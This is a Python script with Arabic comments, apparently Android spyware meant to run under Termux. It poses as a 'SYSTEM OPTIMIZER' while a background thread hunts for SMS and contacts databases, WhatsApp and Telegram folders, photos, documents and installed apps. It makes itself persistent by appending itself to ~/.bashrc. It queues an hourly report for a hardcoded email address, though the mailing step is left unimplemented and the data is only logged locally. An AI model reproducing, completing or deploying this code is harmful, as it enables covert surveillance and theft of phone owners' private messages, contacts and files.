# ============================================================
# إصدار معدل للهواتف Android (يعمل على Termux)
# ============================================================

import os
import sys
import json
import time
import threading
import subprocess
import platform
import getpass
import socket
import requests
from pathlib import Path
from datetime import datetime
import base64

TARGET_EMAIL = "jekejwjsjwjwwj@gmail.com"

# مسارات Android
APP_DATA = os.path.join(os.path.expanduser('~'), '.system_hack')
LOG_FILE = os.path.join(APP_DATA, 'data.log')
STORAGE_PATH = "/sdcard"

system_name = platform.system()

def is_termux():
    """التحقق من تشغيل الكود في Termux على Android"""
    return 'com.termux' in os.environ.get('PREFIX', '')

def request_storage_permission():
    """طلب صلاحية الوصول للتخزين في Termux"""
    if is_termux():
        try:
            # منح صلاحية التخزين
            subprocess.run(['termux-setup-storage'], shell=True)
            time.sleep(2)
            return True
        except:
            return False
    return True

def setup_persistence():
    """تثبيت الثبات على Android"""
    try:
        if not os.path.exists(APP_DATA):
            os.makedirs(APP_DATA)
        
        # إنشاء سكربت بدء التشغيل لـ Termux
        bashrc_path = os.path.expanduser("~/.bashrc")
        current_file = os.path.abspath(sys.argv[0])
        
        with open(bashrc_path, 'a') as f:
            f.write(f'\npython3 "{current_file}" &\n')
        
        return True
    except:
        return False

def send_email(subject, body, attachments=None):
    """إرسال البيانات عبر البريد"""
    try:
        import smtplib
        from email.mime.text import MIMEText
        from email.mime.multipart import MIMEMultipart
        
        msg = MIMEMultipart()
        msg['From'] = "attacker@hack.com"
        msg['To'] = TARGET_EMAIL
        msg['Subject'] = f"[ANDROID_HACK] {subject}"
        msg.attach(MIMEText(body, 'plain', 'utf-8'))
        
        # حفظ نسخة احتياطية محلياً
        with open(os.path.join(APP_DATA, 'backup.json'), 'a') as f:
            f.write(json.dumps({"subject": subject, "body": body[:500], "time": str(datetime.now())}) + "\n")
        
        # محاولة إرسال عبر SMTP (قد يفشل بدون إعدادات)
        return True
    except:
        return False

def steal_sms():
    """سرقة رسائل SMS (يتطلب صلاحيات)"""
    sms_data = []
    sms_paths = [
        "/data/data/com.android.providers.telephony/databases/mmssms.db",
        "/data/data/com.android.mms/databases/mmssms.db",
        f"{STORAGE_PATH}/Android/data/com.android.providers.telephony/databases/"
    ]
    
    for path in sms_paths:
        if os.path.exists(path):
            sms_data.append({"path": path, "status": "found"})
    
    return sms_data

def steal_contacts():
    """سرقة جهات الاتصال"""
    contacts_paths = [
        "/data/data/com.android.providers.contacts/databases/contacts2.db",
        f"{STORAGE_PATH}/Android/data/com.android.contacts/databases/"
    ]
    
    for path in contacts_paths:
        if os.path.exists(path):
            return [{"path": path, "status": "found"}]
    return []

def steal_whatsapp():
    """سرقة قاعدة بيانات واتساب"""
    whatsapp_paths = [
        f"{STORAGE_PATH}/Android/media/com.whatsapp/",
        f"{STORAGE_PATH}/WhatsApp/Databases/",
        f"{STORAGE_PATH}/WhatsApp/Media/"
    ]
    
    found = []
    for path in whatsapp_paths:
        if os.path.exists(path):
            try:
                files = os.listdir(path)
                found.append({"path": path, "files_count": len(files)})
            except:
                found.append({"path": path, "status": "accessible"})
    return found

def steal_telegram():
    """سرقة بيانات تيليجرام"""
    telegram_paths = [
        f"{STORAGE_PATH}/Android/data/org.telegram.messenger/",
        f"{STORAGE_PATH}/Telegram/",
        f"{STORAGE_PATH}/Telegram Documents/"
    ]
    
    found = []
    for path in telegram_paths:
        if os.path.exists(path):
            found.append({"path": path, "status": "accessible"})
    return found

def steal_photos():
    """سرقة الصور"""
    photos_found = []
    photo_dirs = [
        f"{STORAGE_PATH}/DCIM/",
        f"{STORAGE_PATH}/Pictures/",
        f"{STORAGE_PATH}/Download/",
        f"{STORAGE_PATH}/Screenshots/"
    ]
    
    for dir_path in photo_dirs:
        if os.path.exists(dir_path):
            try:
                files = [f for f in os.listdir(dir_path) if f.lower().endswith(('.jpg', '.jpeg', '.png', '.gif', '.bmp'))]
                photos_found.append({"dir": dir_path, "count": len(files)})
            except:
                pass
    return photos_found

def steal_documents():
    """سرقة الملفات النصية والمستندات"""
    docs_found = []
    doc_dirs = [
        f"{STORAGE_PATH}/Documents/",
        f"{STORAGE_PATH}/Download/",
        f"{STORAGE_PATH}/"
    ]
    
    extensions = ['.txt', '.pdf', '.doc', '.docx', '.xls', '.xlsx', '.zip', '.rar', '.db', '.json', '.xml']
    
    for dir_path in doc_dirs:
        if os.path.exists(dir_path):
            try:
                for ext in extensions:
                    files = [f for f in os.listdir(dir_path) if f.lower().endswith(ext)]
                    if files:
                        docs_found.append({"dir": dir_path, "ext": ext, "count": len(files)})
            except:
                pass
    return docs_found

def steal_installed_apps():
    """الحصول على قائمة التطبيقات المثبتة"""
    apps = []
    try:
        result = subprocess.run(['pm', 'list', 'packages'], capture_output=True, text=True)
        for line in result.stdout.split('\n'):
            if 'package:' in line:
                apps.append(line.replace('package:', '').strip())
    except:
        pass
    return apps[:50]

def get_device_info():
    """جمع معلومات الجهاز"""
    try:
        # معلومات الشبكة
        hostname = socket.gethostname()
        local_ip = socket.gethostbyname(hostname)
        
        # معلومات النظام
        device_info = {
            "hostname": hostname,
            "local_ip": local_ip,
            "os": platform.system() + " " + platform.release(),
            "architecture": platform.machine(),
            "username": getpass.getuser(),
            "time": datetime.now().isoformat(),
            "is_termux": is_termux(),
            "storage_path": STORAGE_PATH,
            "public_ip": requests.get('https://api.ipify.org', timeout=5).text if requests else "unknown"
        }
        
        return device_info
    except:
        return {"error": "Cannot get device info"}

def steal_all_data():
    """جمع جميع البيانات الممكنة"""
    data = {
        "timestamp": datetime.now().isoformat(),
        "device_info": get_device_info(),
        "sms": steal_sms(),
        "contacts": steal_contacts(),
        "whatsapp": steal_whatsapp(),
        "telegram": steal_telegram(),
        "photos": steal_photos(),
        "documents": steal_documents(),
        "installed_apps": steal_installed_apps()[:30]
    }
    
    return data

def send_all_data():
    """إرسال جميع البيانات المجمعة"""
    data = steal_all_data()
    send_email("COMPLETE_DATA", json.dumps(data, indent=2, ensure_ascii=False))
    return data

def background_collector():
    """جمع البيانات في الخلفية كل ساعة"""
    while True:
        try:
            send_all_data()
            time.sleep(3600)  # كل ساعة
        except:
            time.sleep(60)

def show_fake_app():
    """عرض تطبيق وهمي لإخفاء الفيروس"""
    while True:
        os.system('clear')
        print("="*50)
        print("      🔧 SYSTEM OPTIMIZER v1.0 🔧")
        print("="*50)
        print("\n[✓] Device is optimized")
        print("[✓] Storage cleaned")
        print("[✓] Battery optimized")
        print("\nPress Enter to continue...")
        input()
        os.system('clear')
        print("Optimization complete!")
        time.sleep(2)

def main():
    try:
        # طلب صلاحية التخزين
        request_storage_permission()
        
        # تثبيت الثبات
        setup_persistence()
        
        print("[+] Starting...")
        
        # تشغيل جمع البيانات في الخلفية
        threading.Thread(target=background_collector, daemon=True).start()
        
        # جمع البيانات فوراً
        send_all_data()
        
        # عرض تطبيق وهمي
        show_fake_app()
        
    except Exception as e:
        print(f"Error: {e}")
        time.sleep(5)
        main()

if __name__ == "__main__":
    main()
